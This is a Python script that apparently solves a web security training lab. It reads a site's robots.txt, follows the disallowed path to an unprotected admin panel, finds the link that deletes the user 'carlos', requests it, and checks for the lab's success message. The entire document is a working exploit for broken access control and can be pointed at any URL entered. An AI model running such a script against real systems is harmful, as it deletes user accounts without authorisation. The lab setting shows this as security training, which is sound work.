import requests
from urllib.parse import urljoin
from bs4 import BeautifulSoup

base_url = input("Enter lab URL: ")

robots = "robots.txt"

session = requests.Session()

response = session.get(urljoin(base_url, robots))

print("=" * 60)
print("Getting sensitive URLs from robots.txt: ")

for line in response.text.splitlines():
    if line.startswith("Disallow:"):
        disallow_url = line.split(":", 1)[1].strip()
        print(disallow_url)

print("=" * 60)

response = session.get(urljoin(base_url, disallow_url))

soup = BeautifulSoup(response.text, "html.parser")

link = soup.find(
    "a",
    href=lambda href: href and "username=carlos" in href
)

print("Getting carlos delete link: ")

if link:
    carlos_delete_link = link["href"]
    print(carlos_delete_link)

print("=" * 60)

response = session.get(urljoin(base_url, carlos_delete_link))

if "User deleted successfully!" in response.text:
    print("User deleted successfully")
else:
    print("User deletion failed")

response = session.get(base_url)
# print(response.text)
if "Congratulations" in response.text:
    print("Lab Solved!")
else:
    print("[!] Lab Not Solved")